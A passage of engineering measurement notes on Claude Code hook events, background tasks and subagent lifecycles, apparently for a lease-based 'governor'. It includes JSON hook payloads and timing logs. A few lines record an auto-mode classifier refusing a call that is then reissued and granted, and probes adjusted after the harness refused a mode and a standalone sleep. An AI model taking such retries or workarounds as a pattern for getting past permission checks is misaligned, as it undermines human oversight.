| subagent stops with a bg task running (P5, P7) | `SubagentStop`, listing the task as `running`; the task is then **killed** | P7: last heartbeat +4.727 s, `SubagentStop` +4.860 s, no later beat; output file ends `[killed]`; PID gone |

Events registered and **never** fired in any probe: `TaskCreated`, `TaskCompleted`,
`Notification`, `StopFailure`, `PreCompact`, `PostCompact`, `TeammateIdle`, `FileChanged`,
`CwdChanged`, `PermissionDenied`. The names `TaskCreated` and `TaskCompleted` belong to the
task-list tools (`TaskCreate`, `TaskUpdate`), not to background shells.

Six consequences.

1. **The notification's `<tool-use-id>` equals the `PreToolUse` `tool_use_id`, 4 of 4** (P1,
   P2, P3, P5). The lease can be released by the exact key `finish` already uses, with no
   correlation.
2. **A failed background task is reported too**, as `failed`. Exit status does not matter to
   the release: the process has ended either way.
3. **The notification is delivered at the next turn boundary, not at exit.** While the main
   thread is running a foreground tool, the notification waits for it (P3: 4.7 s). So a
   release on this signal can be *late* by up to the length of one foreground tool call,
   never early.
4. **A read of the output is not an end signal** (P3, settling the trap in
   `bash-corpus.md` §2). The 2.1.327 model reads it with `Read` on the task's output file, so
   there is no `BashOutput` event to key on at all. The output file does end with a status line
   (`[exited with code 0]`, `[killed]`) once the task is over, but its path is not in any hook
   payload before the notification.
5. **`Stop.background_tasks` lists the main thread's live shell tasks**, with `id` equal to
   the `backgroundTaskId`, `type: "shell"` and `status: "running"` (P2, P5). After a
   `TaskStop` it is empty (P4). It does not list a subagent's tasks once the subagent has
   stopped (P5), and nothing was measured about a subagent still running at `Stop`.
6. **A subagent's background tasks do not outlive it.** In P5 and P7, `SubagentStop` listed the
   task as running, and it was killed within 0.13 s of that event. In P6, where the task had
   already finished, `SubagentStop` listed nothing. So `SubagentStop` is an end signal for
   every background task the subagent started.

### 26.3 The payloads

Verbatim apart from paths, shortened to `…`.

A timed-out command's `Stop` while it is still running (P2), then its notification:

```json
{"session_id":"9490f484-244b-4182-a6e3-656bf9a66307","transcript_path":"…","cwd":"…/work","prompt_id":"2ea2c52b-2813-47e1-ba5b-0f391e15d331","permission_mode":"bypassPermissions","effort":{"level":"medium"},"hook_event_name":"Stop","stop_hook_active":false,"last_assistant_message":"finished","background_tasks":[{"id":"bqodkcz89","type":"shell","status":"running","description":"echo $$ > fgpid; sleep 15; echo late-done","command":"echo $$ > fgpid; sleep 15; echo late-done"}],"session_crons":[]}
{"session_id":"9490f484-244b-4182-a6e3-656bf9a66307","transcript_path":"…","cwd":"…/work","prompt_id":"d73a981a-a811-49bf-abc3-406cf20193c7","permission_mode":"bypassPermissions","hook_event_name":"UserPromptSubmit","prompt":"<task-notification>\n<task-id>bqodkcz89</task-id>\n<tool-use-id>toolu_01ChpvvobAJBYANa8GBPsDdC</tool-use-id>\n<output-file>…/tasks/bqodkcz89.output</output-file>\n<status>completed</status>\n<summary>Background command \"echo $$ &gt; fgpid; sleep 15; echo late-done\" completed (exit code 0)</summary>\n</task-notification>"}
```

A failed background task (P3):

```json
{"session_id":"6fdb11a5-ee02-4555-a24f-99708a8d923d","transcript_path":"…","cwd":"…/work","prompt_id":"30437f51-56fc-4373-94d7-1186f8534145","permission_mode":"bypassPermissions","hook_event_name":"UserPromptSubmit","prompt":"<task-notification>\n<task-id>b1njo6u3q</task-id>\n<tool-use-id>toolu_01ThrFVc36knsD5dGJ4LbdM8</tool-use-id>\n<output-file>…/tasks/b1njo6u3q.output</output-file>\n<status>failed</status>\n<summary>Background command \"Run background sleep task\" failed with exit code 3</summary>\n</task-notification>"}
```

`TaskStop`, and the `Stop` after it (P4). No `UserPromptSubmit` appears anywhere in P4 after
the kill:

```json
{"session_id":"1cc229e6-ab43-4bbe-8505-3cc9918dc4de","transcript_path":"…","cwd":"…/work","prompt_id":"e34cbe70-ef21-4b72-ab7b-f782137452f7","permission_mode":"bypassPermissions","effort":{"level":"medium"},"hook_event_name":"PostToolUse","tool_name":"TaskStop","tool_input":{"task_id":"b0ta4swmo"},"tool_response":{"message":"Successfully stopped task: b0ta4swmo (echo $$ > bgpid; sleep 60; echo never)","task_id":"b0ta4swmo","task_type":"local_bash","command":"echo $$ > bgpid; sleep 60; echo never"},"tool_use_id":"toolu_01GQoyp9v1EYh1VrgZ26sUQT","duration_ms":6}
{"session_id":"1cc229e6-ab43-4bbe-8505-3cc9918dc4de","transcript_path":"…","cwd":"…/work","prompt_id":"e34cbe70-ef21-4b72-ab7b-f782137452f7","permission_mode":"bypassPermissions","effort":{"level":"medium"},"hook_event_name":"Stop","stop_hook_active":false,"last_assistant_message":"finished","background_tasks":[],"session_crons":[]}
```

A subagent stopping with a background task running (P7). The loop it names wrote its last
timestamp 0.13 s before this event and none after:

```json
{"session_id":"e8453043-aff1-46f9-ad86-ca2657d52b71","transcript_path":"…","cwd":"…/work","prompt_id":"786c0ec6-3a8f-47ff-80d3-ab9b98dd9012","permission_mode":"bypassPermissions","agent_id":"a077b680a6481e488","agent_type":"general-purpose","effort":{"level":"medium"},"hook_event_name":"SubagentStop","stop_hook_active":false,"agent_transcript_path":"…","last_assistant_message":"launched","background_tasks":[{"id":"b4ms9mpju","type":"shell","status":"running","description":"Run background heartbeat loop","command":"echo $$ > subpid; while true; do date +%s.%N >> beats; sleep 0.5; done"}],"session_crons":[]}
```

P6's event log in full, the earbrief shape. The subagent's timed-out command ends near +13.2 s
and nothing at all fires for it:

```
+  3.379 PreToolUse    Agent
+  3.424 SubagentStart agent_id=ad08ea6c22cc50ff3
+  4.232 PreToolUse    Bash  sleep 9, timeout 4000        (agent_id=ad08ea6c…)
+  8.405 PostToolUse   Bash  backgroundTaskId=b0kn8kly4, timedOutAfterMs=4000
+  9.115 PreToolUse    Bash  s1                          ~+13.2  task actually ends
+ 13.204 PostToolUse   Bash  s1                                  (no event)
+ 13.860 PreToolUse    Bash  s2
+ 17.951 PostToolUse   Bash  s2
+ 18.603 PreToolUse    Bash  s3
+ 22.675 PostToolUse   Bash  s3
+ 23.329 PreToolUse    Bash  s4
+ 27.387 PostToolUse   Bash  s4
+ 27.899 SubagentStop  background_tasks=[]
+ 27.967 PostToolUse   Agent
+ 28.384 Stop          background_tasks=[]
+ 28.430 SessionEnd
```

### 26.4 Folded into design.md

§4.1 registers `governor settle` on `UserPromptSubmit`, the eighth hook. §4.3's `Bash` lifecycle
gains a `background` mark and three releases: the notification, `SubagentStop`, and the reaper's
task-file check through `lease.PIDLiveness`. §5.6's release table moves the backgrounded rows off
the TTL. §5.6c records the hold policy, what each alternative costs, and why `Stop`'s
`background_tasks` list (consequence 5) is measured here but not used. §7 gains the `background`
and `settle` operations and the refusal's `own_background`. §10 and §10.3 are updated, and §13.3
counts the eighth hook.

### 26.5 Still unmeasured

- **An interactive session idle at the prompt.** In headless mode a notification for a task
  that ended after the turn starts a new turn, and `UserPromptSubmit` fires (P2, P5). In an
  interactive session the notification was seen to arrive mid-session (GOV-B41's own
  background test run, delivered into the session's context), but whether `UserPromptSubmit`
  fired for it was not captured, and the idle-at-prompt case was not driven.
- **Whether a subagent's tasks also appear in the main thread's `Stop` while the subagent is
  still running**, for example a background `Agent` still working when the main turn ends.
  `settle` does not rely on it: subagent leases are left to `SubagentStop`.
- **Whether `SubagentStop` kills a background task for an agent that will later be resumed with
  `SendMessage`.** P7 measured an agent that was never resumed.
- **Several notifications in one prompt.** Every notification observed arrived alone.
  `settle` reads every `<tool-use-id>` in the prompt regardless.
- Linux.

## 27. A subagent's own files, and whether `SubagentStop` is ever lost (GOV-B50)

GOV-38 counted agent leases reaped at the 30 min confirmed TTL. This section matches every one
to its subagent and asks the question the trap in GOV-B50 poses: was the subagent still
running, or did its `SubagentStop` never arrive? It is not a hook probe. It is a reading of the
files Claude Code already keeps for every subagent, because those files record each hook that
ran inside the subagent together with the governor's stderr. That makes them direct evidence of
whether `SubagentStop` fired, which no headless probe of a short agent could give for a 78 min
one.

**The headline: `SubagentStop` was not lost. The TTL released live agents.** Of 23
confirmed-TTL reaps, 22 subagents were still running. Each one's `SubagentStop` fired later,
22 of 22, and found no lease. The one lost `SubagentStop` was a subagent killed by the machine
going to sleep.

### 27.0 Provenance

| | |
|---|---|
| Claude Code | 2.1.310 to 2.1.330 (the versions recorded in the 370 subagent transcripts) |
| Host | macOS 25.4.0, darwin/arm64 |
| Date | 2026-11-23 |
| Sources | `~/.claude/governor/daemon.log` (every `release ... kind=agent`), `~/.claude/projects/*/<session>/subagents/agent-<id>.{jsonl,meta.json}`, `pmset -g log` |

### 27.1 The layout

Beside each session's transcript `<slug>/<session>.jsonl` is a directory `<slug>/<session>/`
whose `subagents/` holds, per subagent:

- `agent-<agent_id>.jsonl`: its transcript. The `<agent_id>` is the same `agent_id` that
  `SubagentStart` and `SubagentStop` carry. Every hook that ran in the subagent appears as an
  `attachment` record with `hookEvent`, `command`, `exitCode` and `stderr`. For `SubagentStop`
  that is `governor release: ok=… reason=… in_use=…`.
- `agent-<agent_id>.meta.json`: about 300 bytes. For example:

```json
{"agentType":"general-purpose","isBuiltIn":true,"launchedWithDefaults":true,"description":"Implement and ship EAR-35","toolUseId":"toolu_01KoPECTnhAQg5PXWnud8i29","spawnDepth":1,"requestShape":"background","requestNonInteractive":true,"pickedEffortModel":"claude-opus-5-5","finished":true}
```

`toolUseId` is the `Agent` call's `tool_use_id` in the parent transcript, and `requestShape`
is `foreground` or `background`.

### 27.2 `finished`

| | n |
|---|---|
| meta files on the machine | 370, one per subagent transcript, none missing |
| `"finished": true` | 365 |
| no `finished` key | 5, all subagents running at the time of reading (transcript written within the last minute) |
| `finished` present but not `true` | 0 |
| meta file's last write minus the subagent's first `SubagentStop` | min 0.0 s, p50 0.0 s, never negative (n=361) |
| `finished: true` with no `SubagentStop` in the transcript | 1, the sleep-killed subagent below |

So `finished` is absent while a subagent runs, is set at its end and never before
`SubagentStop`, and is set on an end that raises no `SubagentStop` too. The latest writes,
up to 4,406 s after the stop, are a resumed agent's file being rewritten.

### 27.3 The reaps

Every `kind=agent ... by=reaper:expired` line, 2026-11-15 to 2026-11-23, 25 in all:

| Reaped | Session | Subagent | Life | `SubagentStop` |
|---|---|---|---|---|
| 11-15 16:34:00 | earbrief `4aabf99f` | Implement and ship EAR-B5 (bg) | 31.7 m | 16:35:40 `no_lease` |
| 11-15 17:24:56 | earbrief `4aabf99f` | Implement and ship EAR-B16 (bg) | 35.2 m | 17:30:08 `no_lease` |
| 11-16 02:36:03 | stepstool `4a7b51df` | *tentative, 30 s.* At 02:35:09 `PreToolUse` granted and the auto-mode classifier then refused the `Agent` call; it was re-issued at 02:35:33 and granted again. FIFO bound the one `SubagentStart` to the older lease, so the second was the one left tentative. One spawn, one lease, correctly | — | — |
| 11-19 10:15:54 | stepstool `1becacfd` | Fix round 1 for T-038 | 01:38:50 to 04:22, ended "Your computer went to sleep mid-response" | **none** |
| 11-21 15:01:44 | stepstool `1becacfd` | Test T-044 | 37.6 m | `no_lease` |
| 11-21 18:11:28 | stepstool `1becacfd` | Implement T-047 | 36.4 m | `no_lease` |
| 11-21 18:48:16 | stepstool `1becacfd` | Test T-047 | 30.2 m | `no_lease` |
| 11-21 19:41:24 | stepstool `1becacfd` | Re-test T-047 fix round | 34.2 m | `no_lease` |
| 11-21 20:15:52 | stepstool `1becacfd` | Fix round 2 for T-047 | 78.2 m | `no_lease` |
| 11-21 21:34:18 | stepstool `1becacfd` | Re-test T-047 round 3 | 49.8 m | `no_lease` |
| 11-21 23:48:02 | stepstool `9628e7e2` | T-040 fix round 1 | 33.0 m | `no_lease` |
| 11-22 04:05:08 | stepstool `9628e7e2` | Test T-042 | 42.0 m | `no_lease` |
| 11-22 05:47:44 | stepstool `9628e7e2` | T-042 fix round 2 | 42.4 m | `no_lease` |
| 11-22 07:01:24 | stepstool `9628e7e2` | T-042 complete the split | 42.4 m | `no_lease` |
| 11-22 08:08:50 | stepstool `9628e7e2` | Implement T-048 | 35.0 m | `no_lease` |
| 11-22 08:43:58 | stepstool `9628e7e2` | Test T-048 | 34.8 m | `no_lease` |
| 11-22 11:33:48 | stepstool `9628e7e2` | T-048 fix round 1, across sleep | 223.0 m wall | `no_lease` |
| 11-22 14:20:54 | stepstool `9628e7e2` | T-048 finish 500-char cap, across sleep | 164.1 m wall | `no_lease` |
| 11-22 19:24:34 | stepstool `9628e7e2` | T-048 fix round 2, across sleep | 256.5 m wall | `no_lease` |
| 11-22 21:03:46 | stepstool `9628e7e2` | T-048 finish round 2 items | 30.1 m | `no_lease` |
| 11-22 21:36:44 | stepstool `9628e7e2` | T-048 reduce by split | 65.6 m | `no_lease` |
| 11-22 22:45:09 | stepstool `9628e7e2` | Implement T-049 | 42.1 m | `no_lease` |
| 11-22 23:27:51 | stepstool `9628e7e2` | T-049 continue after finding | 64.1 m | `no_lease` |
| 11-23 00:32:09 | stepstool `9628e7e2` | Test T-049 | 34.2 m | `no_lease` |
| 11-23 13:14:01 | edgefinder `b961a293` | *tentative, 30 s.* EF-B18, `isolation: worktree`, `run_in_background`. `SubagentStart` came 34.9 s after `PreToolUse`, and its confirm answered `ok=false`, so the subagent ran with no lease | — | — |

A release whose `release - held` lands within 1 s of a subagent's first record is matched by
that, 19 of the 23 confirmed. `held` is on the monotonic clock, which stops while the Mac
sleeps (design.md §5.6d), so the other four are matched by the subagent that was running across
the sleep, read against `pmset -g log`.

Consequences:

1. **`SubagentStop` fires for a subagent that ends normally, however long it ran.** That held
   for 22 of 22, up to 257 min. Its `agent_id` matched the confirm's, because the release
   *found* the agent and answered `no_lease` rather than nothing.
2. **`SubagentStop` does not fire for a subagent killed by sleep mid-response** (1 of 1). Its
   meta file was finished all the same.
3. **The confirmed TTL's bound was wrong by two orders of magnitude.** Over the 360 governed
   subagents (those whose `SubagentStop` ran `governor release`), life is p50 6.4 min, p90
   30.2 min, p99 223.0 min, max 731.6 min. 10.3% outlive 30 min, 1.9% outlive 2 h.
4. **The tentative TTL is shorter than the gap to a late `SubagentStart`.** 35 s from `PreToolUse` to
   `SubagentStart` for an `isolation: worktree` agent, against a 30 s tentative TTL. This is
   not this story's question; it is GOV-B55. **Corrected by §28:** the gap is auto mode holding
   every tool until its message has finished streaming, not the worktree.

### 27.4 Folded into design.md

§5.6e records the decision: a confirmed Agent lease is renewed at its TTL while
`lease.Liveness.Working` finds its meta file unfinished and its transcript written since the
grant or last renewal. §5.6's opening states it. §10.3 gains the unmeasured cases below.

### 27.5 Still unmeasured

- **Nested subagents.** All 370 meta files are `spawnDepth: 1`. Where a depth-2 subagent's files
  live was not observed. `Working` finds them by `projects/*/<session>/subagents/agent-<id>`
  and reads "not found" as "not working", so the cost of a different layout is today's TTL.
- **A subagent resumed with `SendMessage`.** Whether its meta file loses `finished` while it runs
  again. If it does not, a resumed agent past its TTL is reaped as today.
- **A session started with a `CLAUDE_CONFIG_DIR` other than the daemon's.** Not found, so the
  TTL applies, as above.
- Linux.

---

## 28. When a spawn starts: auto mode holds every tool until its message ends (GOV-B55)

### 28.0 Provenance

| | |
|---|---|
| Claude Code | 2.1.331 for the probes; 2.1.310 to 2.1.330 in the transcripts |
| Measured | 2026-11-23 |
| Story | GOV-B55 |

§27.3 consequence 4 recorded an `isolation: worktree` agent whose `SubagentStart` came 34.9 s
after its `PreToolUse`, past the 30 s tentative TTL, so it ran with no lease. That section
supposed the gap was worktree creation. **It was not.** The gap is the permission mode.

### 28.1 Method

**Transcripts.** Every `projects/<slug>/<session>/subagents/agent-<id>.meta.json` on the
machine names its spawn's `toolUseId`. `t0` is the parent transcript's `PreToolUse:Agent` hook
attachment for that id; `t1` is the first `SubagentStart` hook attachment in the subagent's own
`.jsonl`. 369 of 370 subagents had both (one lacked the `PreToolUse` attachment). Spawns were
then grouped by the parent's assistant `message.id`, to find several Agent calls in one message.

**Probes.** §12's harness: the `cat > file` hook on `PreToolUse`/`PostToolUse` (matcher
`Agent`), `SubagentStart` and `SubagentStop`, in a scratch git repo, with
`--settings <probe>/settings.json --setting-sources ""`, `--model sonnet`, and every subagent
told to reply "done" and use no tools. Two repos: *small* (1 tracked file) and *large* (20,000
tracked files in 200 directories). A batch is three Agent calls the transcript shows in one
assistant message, each with a freshly written ~3,400-character prompt, `run_in_background`
as stated. `--permission-mode bypassPermissions` was refused by the session's own auto-mode
classifier, so the default mode stands in for it.

### 28.2 Transcripts

| | n | p50 | p90 | max | > 30 s |
|---|---|---|---|---|---|
| no isolation | 360 | 0.12 s | 0.32 s | 3.31 s | 0 |
| `isolation: worktree` | 8 | 15.16 s | 32.57 s | 35.05 s | 2 |

Taken alone this table blames the worktree, and §27.3 did. But **only three messages on the
whole machine carried more than one Agent call**, all three in edgefinder session `b961a293`,
all `isolation: worktree`, all background, all in `permissionMode: auto`. Every one of the 360
others was a single Agent call. In each of the three bursts the `PreToolUse` hooks ran ~16 s
apart, about 50 ms after each tool_use block was written while the message streamed. Then every
`SubagentStart` and every tool result came together, 0.6 to 0.75 s after the **last**
`PreToolUse`:

| Burst (UTC) | `PreToolUse` | `SubagentStart` | Delay | Confirm |
|---|---|---|---|---|
| 17:43 | 17:43:17.5, 17:43:32.6 | 17:43:33.3 | 15.8, 0.7 s | ok, ok |
| 18:13 | 18:13:31.1, 18:13:47.9, 18:14:05.0 | 18:14:05.8 to 06.1 | 35.0, 18.1, 0.8 s | `no_pending_lease`, ok, ok |
| 20:15 | 20:15:35.1, 20:15:53.2, 20:16:07.1 | 20:16:07.7 | 32.6, 14.5, 0.6 s | ok, ok, `no_pending_lease` |

The 20:15 burst lost a lease too, which §27.3 missed: `daemon.log` has L-0055 released at
20:16:05 UTC, `held=30.182s by=reaper:expired`, two seconds before its burst started. Which
subagent ran unleased is FIFO's choice, not the lapsed lease's: in both bursts the refused
confirm was not the spawn whose lease lapsed.

### 28.3 Probes

Delay from each spawn's `PreToolUse` to its `SubagentStart`, in spawn order:

| Run | Mode | Repo | Shape | Delays |
|---|---|---|---|---|
| A, A2, A3 | default | small | 1 × worktree | 0.261, 0.254, 0.279 s |
| B, B2, B3 | default | large | 1 × worktree | 3.538, 2.527, 2.398 s |
| C | default | large | 1 × no isolation | 0.155 s |
| D | default | small | batch, no isolation, background | 0.180, 0.232, 0.062 s |
| E | default | small | batch, no isolation, foreground | 0.080, 0.071, 0.081 s |
| F | default | small | batch, worktree, background | 0.314, 0.227, 0.344 s |
| I | acceptEdits | small | batch, no isolation, background | 0.104, 0.055, 0.052 s |
| **G** | **auto** | small | batch, **worktree**, background | **19.13, 9.37, 0.41 s** |
| **G2** | **auto** | small | batch, **worktree**, background | **20.03, 10.27, 0.56 s** |
| **H** | **auto** | small | batch, **no isolation**, background | **18.43, 8.86, 0.13 s** |
| **H2** | **auto** | small | batch, **no isolation**, background | **19.04, 9.12, 0.16 s** |

### 28.4 Consequences

1. **In `auto` permission mode a tool runs when its message has finished streaming, not when
   its `PreToolUse` ran.** `PreToolUse` fires as each tool_use block is complete. The tool, its
   worktree, its `SubagentStart` and its result all wait for the end of the message. In the
   default and `acceptEdits` modes each Agent call starts as soon as its block is complete,
   batch or not. `permission_mode` is on the `PreToolUse` payload.
2. **So the delay is the time to write the rest of the message, and nothing bounds it.** About
   9.5 s per ~3.4k-character prompt on Sonnet, about 16 s per 4 to 6k on Opus. The first of
   three spawns waited 18 to 20 s and 35 s respectively. A fourth or fifth spawn, or prose after
   the calls, adds more.
3. **Isolation is not the cause.** G and H differ only in `isolation`, and their delays match
   to within a second. The control the GOV-B55 traps asked for, a non-worktree spawn in the same
   repo, starts in 0.155 s (C).
4. **A worktree costs its checkout, which grows with the repo.** 0.25 to 0.28 s with 1 tracked
   file, 2.4 to 3.5 s with 20,000. edgefinder tracks 231, so its worktrees were well under a
   second of its 35.
5. **The `PreToolUse`/`SubagentStart` interleaving §10.3 listed as unmeasured does not hold in
   auto mode.** Every `PreToolUse` of the batch comes first, then every `SubagentStart`. FIFO
   correlation still binds one lease per subagent, and in one session they are interchangeable.
6. **Found in passing, not this story:** a subagent can record several `SubagentStart`s, up to
   six in `b961a293`. One subagent's second start came just after its "waiting on its own
   background work" notification, with no `SendMessage` from the parent, and its confirm
   answered `no_pending_lease`. A subagent woken by its own background task therefore runs
   with no lease.

### 28.5 Folded into design.md

§5.6f records the decision: a confirm that finds no pending lease reinstates the session's
oldest tentative Agent lease that the reaper lapsed within the last 10 min. §10.3 loses the
interleaving question.

### 28.6 Still unmeasured

- Interactive `default` mode (only `-p` default was probed). The edgefinder session was
  interactive and auto; whether interactive default defers tools has not been seen.
- `plan` and `dontAsk` modes.
- Whether a message that ends in prose after its Agent calls delays them further. It would,
  if consequence 1 is the whole mechanism.
- Linux.

## 29. A background subagent goes idle, and its own task wakes it (GOV-B56)

§28.4 consequence 6 noted a subagent with six `SubagentStart`s, all after its first answered
`no_pending_lease`. This section measures what those starts are. **A background subagent
(`run_in_background: true` on the `Agent` call) fires `SubagentStop` every time it ends a turn,
not only when it is finished. A background task it left running survives that stop, and the
task's end wakes it: a second `SubagentStart` with the same `agent_id` and no `PreToolUse`
anywhere.** The idle stop has already released its lease, so before GOV-B56 the woken subagent
ran with none. A foreground subagent behaves as §26 measured: its tasks are killed at its stop
and nothing wakes it.

### 29.0 Provenance

| | |
|---|---|
| Claude Code | **2.1.331** for the probes; 2.1.316 to 2.1.330 in the transcripts |
| Host | macOS 25.4.0, darwin/arm64 |
| Measured | 2026-11-23 |
| Model | `sonnet` |
| Story | GOV-B56 |

### 29.1 Method

**Transcripts.** Every `projects/<slug>/<session>/subagents/agent-<id>.jsonl` on the machine
records each `SubagentStart` and `SubagentStop` hook as an attachment carrying the governor's
own stderr (`governor confirm: ok=... reason=...`, `governor release: ok=...`), and the
`.meta.json` beside it says whether the spawn was `requestShape: "background"` or
`"foreground"`. A wake's trigger is the user record just before its `SubagentStart`.

**Probes.** A scratch git repo, `--settings <probe>/settings.json --setting-sources ""`,
`--model sonnet`, `--allowedTools "Bash Agent"`. A capture hook on `PreToolUse` and
`PostToolUse` (`matcher: "*"`), `SubagentStart`, `SubagentStop`, `Stop`, `UserPromptSubmit` and
`SessionEnd` writes each payload to **its own file** named by arrival time. (A single appended
log interleaved concurrent hooks' writes into one line in the first run.) The subagent is told
to run, with `run_in_background: true`, a heartbeat that writes its PID and then a timestamp
every 0.5 s, 40 times (20 s), then reply `launched` and end its turn without waiting, and reply
`finished` if told the command finished. A count of 40 heartbeats means the task was never
killed.

**`-p` cannot show the wake; a held-open stream-json session can.** In plain `claude -p` the
session ends with the main thread's turn and kills the task (W1, 15 of 40 beats). Keeping the
main thread busy does not help either: with a foreground wait on the main thread (W1c, W1d) the
task ran to 40 beats, but the subagent's completion notification was appended to its transcript
only at session end (03:34:35 for a task that ended at 03:33:59) and the subagent never ran
again. What reproduces an interactive session is a main thread that is **idle** between turns:
`claude -p --input-format stream-json --output-format stream-json --verbose` with one user
message and stdin held open for 70 s. The main thread spawns the agent, replies `spawned` and
ends its turn. (A plain foreground `sleep 45` on the main thread is refused by Claude Code itself
as a standalone sleep; W1b.)

| Probe | Mode | `Agent` call | Shape |
|---|---|---|---|
| S1 | default | `run_in_background: true` | stream-json, held 70 s |
| S2 | auto | `run_in_background: true` | stream-json, held 70 s |
| S3 | default | foreground | stream-json, held 70 s |

### 29.2 Transcripts

375 subagents on this machine ran under the governor's hooks: 130 background spawns and 245
foreground.

| | subagents | more than one `SubagentStart` |
|---|---|---|
| background | 130 | **17** |
| foreground | 245 | **0** |

Those 17 subagents had 37 wakes between them, in earbrief, edgefinder, stepstool and this repo,
2026-11-14 to 11-23:

| What came just before the wake | Wakes | Confirm answered |
|---|---|---|
| `[SYSTEM NOTIFICATION ...] automated background-task event`, no parent tool call | **36** | `no_pending_lease`, all 36 |
| the parent's `SendMessage` (`The coordinator sent a message while you were working`) | 1 | `ok=true lease="L-0037"` |

16 of the 17 started leased; the 17th is `a840d0d9`, whose first start was the lapsed spawn of
§28.2. Every `SubagentStart` after the first is preceded by a `SubagentStop`. The idle gap from
that stop to the wake had p50 129 s and max 4,245 s (71 min). The woken subagents then worked
with no lease for 5,374 s in all (1.5 h), counted from each unleased wake to the next stop.

`a3a16c4a` (edgefinder `b961a293`, Claude Code 2.1.330) shows the whole mechanism:

```
20:16:07.683  SubagentStart   governor confirm: ok=true reason="" lease="L-0056" in_use=2
20:26:52.943  Bash sleep 40, run_in_background: true          -> task boczi41py
20:26:54.947  "Waiting for the build slot before running tests."   (turn ends)
20:26:55.578  SubagentStop    governor release: ok=true reason="" lease="" in_use=2
20:27:23.208  [SYSTEM NOTIFICATION - NOT USER INPUT] ... automated background-task event
20:27:23.328  SubagentStart   governor confirm: ok=false reason="no_pending_lease" lease="" in_use=2
20:27:29.787  SubagentStop    governor release: ok=false reason="no_lease"
20:27:33.877  SubagentStart   governor confirm: ok=false reason="no_pending_lease"
   ... two more idle/wake cycles, then pytest, all of it unleased, to 20:34:41
```

The one leased wake is the exception that proves the rule. `ab6d2584`'s second start at
18:27:32.677 followed the parent's `SendMessage` at 18:27:32.298, whose `PreToolUse` the gate
answered `granted lease L-0037 (5/4 in use)`. A resume through `SendMessage` is governed
(§8.3); a wake by a task is not, because nothing fires before it but `SubagentStart`.

### 29.3 Probes

Times from the session's first event.

**S1, background agent, default mode:**

```
+  2.890 PreToolUse       Agent                               (main)
+  2.933 SubagentStart    agent=ae7683e44cec32a5f
+  2.933 PostToolUse      Agent  resp={"isAsync":true,"status":"async_launched","agentId":"ae7683e44cec32a5f"}
+  4.010 Stop             bg=[subagent running ae7683e44cec32a5f]   last='spawned'
+  5.180 PreToolUse       Bash   agent=ae7683e44cec32a5f
+  5.288 PostToolUse      Bash   agent=ae7683e44cec32a5f  resp={"backgroundTaskId":"br8i8xjdp"}
+  6.416 SubagentStop     agent=ae7683e44cec32a5f  bg=[subagent running ae7683e44cec32a5f, shell running br8i8xjdp]  last='launched'
+  6.497 UserPromptSubmit <task-notification><task-id>ae7683e44cec32a5f</task-id><tool-use-id>toolu_014X...
+  7.885 Stop             bg=[shell running br8i8xjdp]
         (the task ends near +25.3 s)
+ 25.811 SubagentStart    agent=ae7683e44cec32a5f
+ 26.802 SubagentStop     agent=ae7683e44cec32a5f  bg=[subagent running ae7683e44cec32a5f]  last='finished'
+ 26.837 UserPromptSubmit <task-notification><task-id>ae7683e44cec32a5f</task-id><output-file>...
+ 28.293 Stop             bg=[]
+ 69.424 SessionEnd
beats = 40
```

**S2, background agent, auto mode:** the same sequence. In auto mode the subagent ends each
turn with a `SubagentHandback` tool call (`{"message":"launched"}`), and the parent receives an
`<agent-message from="acc693a107e281c8f"> [Subagent hand-back]` prompt. The `SubagentStop` after
the hand-back still lists the shell task running, and the task's end wakes the subagent at
+26.561 for a second hand-back (`finished`). 40 beats.

**S3, foreground agent, default mode:**

```
+  2.843 PreToolUse       Agent                               (main)
+  2.889 SubagentStart    agent=ab57e784fce4848cb
+  4.951 PostToolUse      Bash   agent=ab57e784fce4848cb  resp={"backgroundTaskId":"b4i5nu3jd"}
+  5.715 SubagentStop     agent=ab57e784fce4848cb  bg=[shell running b4i5nu3jd]  last='launched'
+  5.821 PostToolUse      Agent  resp={"status":"completed","agentId":"ab57e784fce4848cb"}
+  7.691 Stop             bg=[]
+ 78.545 SessionEnd
beats = 2
```

The payloads, verbatim apart from paths (S1):

```json
{"session_id":"8bec3c8f-1f2d-4ada-ac78-17f4d4c90330","cwd":"<P>/S1","prompt_id":"73d78ffc-ee69-4e41-8283-c3bf7cb28d5b","agent_id":"ae7683e44cec32a5f","agent_type":"general-purpose","hook_event_name":"SubagentStart"}
{"session_id":"8bec3c8f-1f2d-4ada-ac78-17f4d4c90330","cwd":"<P>/S1","prompt_id":"73d78ffc-ee69-4e41-8283-c3bf7cb28d5b","permission_mode":"default","agent_id":"ae7683e44cec32a5f","agent_type":"general-purpose","effort":{"level":"medium"},"hook_event_name":"SubagentStop","stop_hook_active":false,"last_assistant_message":"launched","background_tasks":[{"id":"ae7683e44cec32a5f","type":"subagent","status":"running","description":"Run background heartbeat command","agent_type":"general-purpose"},{"id":"br8i8xjdp","type":"shell","status":"running","description":"Run background heartbeat loop","command":"echo $$ > <P>/S1/pid; for i in $(seq 1 40); do date +%s >> <P>/S1/beats; sleep 0.5; done; echo finished"}],"session_crons":[]}
{"session_id":"8bec3c8f-1f2d-4ada-ac78-17f4d4c90330","cwd":"<P>/S1","prompt_id":"b1f58766-d911-4044-8a08-9a7d2c03c90d","agent_id":"ae7683e44cec32a5f","agent_type":"general-purpose","hook_event_name":"SubagentStart"}
{"session_id":"8bec3c8f-1f2d-4ada-ac78-17f4d4c90330","cwd":"<P>/S1","prompt_id":"b1f58766-d911-4044-8a08-9a7d2c03c90d","permission_mode":"default","agent_id":"ae7683e44cec32a5f","agent_type":"general-purpose","effort":{"level":"medium"},"hook_event_name":"SubagentStop","stop_hook_active":false,"last_assistant_message":"finished","background_tasks":[{"id":"ae7683e44cec32a5f","type":"subagent","status":"running","description":"Run background heartbeat command","agent_type":"general-purpose"}],"session_crons":[]}
```

### 29.4 Consequences

1. **A background subagent's `SubagentStop` means "this turn ended", not "this agent ended".**
   It fires at every idle point (S1, S2, and every one of the 17 transcripts), and the parent is
   sent a `<task-notification>` for the agent with its interim result each time.
2. **A background subagent's tasks are not killed at its stop** (S1, S2: 40 of 40 beats). This
   is the opposite of §26 consequence 6, which measured foreground subagents and still holds for
   them on 2.1.331 (S3: 2 beats, no wake). GOV-B41's `ReleaseBackgroundOf` releases a background
   subagent's backgrounded builds at its first idle stop while they are still running.
3. **The task's end wakes the subagent with a `SubagentStart` and nothing else.** The same
   `agent_id`, a new `prompt_id`, no `PreToolUse`, no `SendMessage`. The two `SubagentStart`
   payloads have the same shape; only an `agent_id` already seen tells a wake from a spawn.
4. **`background_tasks` tells a background subagent's stop from a foreground one's.** A
